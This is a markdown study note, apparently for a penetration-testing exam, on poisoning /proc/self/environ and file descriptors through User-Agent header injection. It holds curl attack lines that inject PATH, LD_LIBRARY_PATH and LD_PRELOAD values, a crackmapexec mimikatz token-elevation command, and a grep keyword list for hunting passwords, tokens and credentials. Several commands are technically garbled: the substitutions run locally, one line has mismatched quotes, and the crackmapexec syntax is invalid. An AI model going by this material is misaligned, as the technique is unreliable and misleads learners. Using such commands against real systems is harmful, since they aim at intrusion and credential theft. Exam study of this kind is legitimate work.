```markdown
---
tags:
  - cpts
  - penetration-testing
  - process-poisoning
date: "2023-11-09"
status: complete
difficulty: intermediate
---

# Process Poisoning

> **🎯 Objective:** Understand and exploit process poisoning via `/proc/self/environ` and `/proc/self/fd/N`.

---

## 📋 Overview

Process poisoning involves manipulating environment variables or file descriptors of running processes to gain unauthorized access. This technique is often used in scenarios where an attacker can inject malicious data into a vulnerable application's environment.

**Key Concepts:**
- Environment Variables
- File Descriptors
- `/proc` filesystem
- User-Agent Header Injection

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
nmap -sC -sV <TARGET_IP>
```

### Service-Specific Enumeration
```bash
curl -I http://<TARGET_IP>/path/to/vulnerable/app
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `/proc/self/environ` | Contains environment variables of the current process. |
| `/proc/<PID>/fd/N` | Represents file descriptors for a specific PID. |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| User-Agent header injection vulnerability | Allows manipulation of environment variables and file descriptors. | High |
| Insecure API endpoints accepting arbitrary headers | Can lead to process poisoning attacks. | Medium |

### Misconfiguration Checklist
- [ ] Vulnerable web application accepts User-Agent header.
- [ ] Lack of validation for injected data in `/proc/self/environ`.
- [ ] Unrestricted access to file descriptors via HTTP requests.

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: User-Agent Header Injection
```bash
curl -H "User-Agent: $(echo -n 'INJECT=malicious_data')" http://<TARGET_IP>/path/to/vulnerable/app
```

### Attack Vector 2: Environment Variable Manipulation
```bash
curl -H "User-Agent: $(echo -n 'PATH=/tmp;LD_LIBRARY_PATH=/tmp')/malicious_binary" http://<TARGET_IP>/path/to/vulnerable/app
```

### Attack Vector 3: File Descriptor Hijacking
```bash
curl -H "User-Agent: $(echo -n '/proc/self/fd/<FD_NUMBER>')/malicious_file' http://<TARGET_IP>/path/to/vulnerable/app
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
curl -H "User-Agent: $(echo -n 'LD_PRELOAD=/tmp/malicious.so')/malicious_binary" http://<TARGET_IP>/path/to/vulnerable/app
```

### Persistence & Lateral Movement
```bash
crackmapexec win <TARGET_IP> -u user -p password --mimikatz "privilege::debug + token::elevate"
```

---

## 🗺️ Exam Mental Model

```text
Process Poisoning -> User-Agent Header Injection -> Environment Variable Manipulation -> File Descriptor Hijacking
```

> [!SUCCESS] Process Poisoning Rule of Thumb
> Always check if a web application accepts and processes the User-Agent header without validation.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| User-Agent Header Injection | Monitor for unusual or malicious-looking User-Agent strings. | Validate and sanitize all HTTP headers before processing them. |
| Environment Variable Manipulation | Use tools like `auditd` to detect changes in environment variables. | Restrict access to `/proc/self/environ` and similar files. |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. User-Agent header injection can be used to manipulate process environment variables.
> 2. File descriptors can be hijacked via HTTP requests if the application is vulnerable.
> 3. Validate all input data, especially headers and environment variables.

---

## 🔗 Related Topics

- [[Web Application Security]]
- [[Linux Privilege Escalation]]
- [[HTTP Headers]]

---

## 🧪 Practice

- [ ] HTB Room: `process_poisoning`
- [ ] CTF Challenge: `user_agent_injection`
- [ ] Reproduce exploit manually without tools
```